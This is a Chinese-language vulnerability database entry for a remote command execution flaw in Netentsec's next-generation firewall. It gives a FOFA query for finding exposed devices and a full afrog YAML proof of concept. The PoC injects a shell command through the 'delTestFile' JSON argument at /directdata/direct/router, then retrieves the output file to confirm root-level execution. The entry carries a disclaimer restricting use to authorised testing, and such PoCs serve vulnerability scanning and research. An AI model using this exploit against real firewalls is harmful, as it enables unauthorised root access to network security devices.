---
title: 'netentsec-fiewall-heartbeat-php-rce: 网康 下一代防火墙 HeartBeat.php 远程命令执行'
cve: ''
severity: 高危
type: ''
vendor: 网康
product: 网康 下一代防火墙
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/netentsec-fiewall-heartbeat-php-rce.yaml
biupoc_url: https://poc.biu.life/ti/eVOEpPfClYEPSa2xgE_MEfQS4B3LXJyOX3zCtYQu6btzvIJtwiAChwBwwu84sZ60mjOS1_4AQYfE0Ub0akOxEt9RKiAdDvcMdGY5n4FUGRgXEfrciyKrEaTubDL_H4Hy5OnnIKViUqCIncqWVwxNrf12jf8MReg
references:
- https://peiqi.wgpsec.org/wiki/iot/%E5%A5%87%E5%AE%89%E4%BF%A1/%E7%BD%91%E5%BA%B7%20%E4%B8%8B%E4%B8%80%E4%BB%A3%E9%98%B2%E7%81%AB%E5%A2%99%20HeartBeat.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://zhuanlan.zhihu.com/p/608955021
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E7%BD%91%E5%BA%B7-%E4%B8%8B%E4%B8%80%E4%BB%A3%E9%98%B2%E7%81%AB%E5%A2%99-router-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Awesome-POC
- https://www.saury.net/1707.html
- https://peiqi.wgpsec.org/wiki/iot/%E5%A5%87%E5%AE%89%E4%BF%A1/%E7%BD%91%E5%BA%B7%20NS-ASG%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3%20index.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://www.ddosi.org/iot-vulnerability-wiki/
---

# netentsec-fiewall-heartbeat-php-rce: 网康 下一代防火墙 HeartBeat.php 远程命令执行

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eVOEpPfClYEPSa2xgE_MEfQS4B3LXJyOX3zCtYQu6btzvIJtwiAChwBwwu84sZ60mjOS1_4AQYfE0Ub0akOxEt9RKiAdDvcMdGY5n4FUGRgXEfrciyKrEaTubDL_H4Hy5OnnIKViUqCIncqWVwxNrf12jf8MReg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：网康 下一代防火墙
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

网康 下一代防火墙 HeartBeat.php文件存在远程命令执行漏洞，攻击者通过构造请求包即可获取服务器Root权限fofa: app="网康科技-下一代防火墙"

## PoC

```yaml
id: netentsec-fiewall-heartbeat-php-rce

info:
  name: 网康 下一代防火墙 HeartBeat.php 远程命令执行
  author: zan8in
  severity: high
  verified: false
  description: |-
    网康 下一代防火墙 HeartBeat.php文件存在远程命令执行漏洞，攻击者通过构造请求包即可获取服务器Root权限
    fofa: app="网康科技-下一代防火墙"
  tags: netentsec,rce,网康,firewall
  created: 2025/03/19

set:
  randstr: randomLowercase(6)
rules:
  r0:
    request:
      method: POST
      path: /directdata/direct/router
      headers:
        Content-Type: application/json
      body: |
        {"action":"NS_Rpc_HeartBeat","method":"delTestFile","data": ["/var/www/tmp/1.txt;id>{{randstr}}.txt"],"type":"rpc","tid":11,"f8839p7rqtj":"="}
    expression: response.status == 200 && response.body.bcontains(b'"action":') && response.body.bcontains(b'"NS_Rpc_HeartBeat"')
  r1:
    request:
      method: GET
      path: /{{randstr}}.txt
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_netentsec-fiewall-heartbeat-php-rce-网康-下一代防火墙-heartbeat-php-远程命令执行.yaml`](../../pocs/2025/2025_netentsec-fiewall-heartbeat-php-rce-网康-下一代防火墙-heartbeat-php-远程命令执行.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/netentsec-fiewall-heartbeat-php-rce.yaml
- https://peiqi.wgpsec.org/wiki/iot/%E5%A5%87%E5%AE%89%E4%BF%A1/%E7%BD%91%E5%BA%B7%20%E4%B8%8B%E4%B8%80%E4%BB%A3%E9%98%B2%E7%81%AB%E5%A2%99%20HeartBeat.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://zhuanlan.zhihu.com/p/608955021
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E7%BD%91%E5%BA%B7-%E4%B8%8B%E4%B8%80%E4%BB%A3%E9%98%B2%E7%81%AB%E5%A2%99-router-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Awesome-POC
- https://www.saury.net/1707.html
- https://peiqi.wgpsec.org/wiki/iot/%E5%A5%87%E5%AE%89%E4%BF%A1/%E7%BD%91%E5%BA%B7%20NS-ASG%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3%20index.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://www.ddosi.org/iot-vulnerability-wiki/
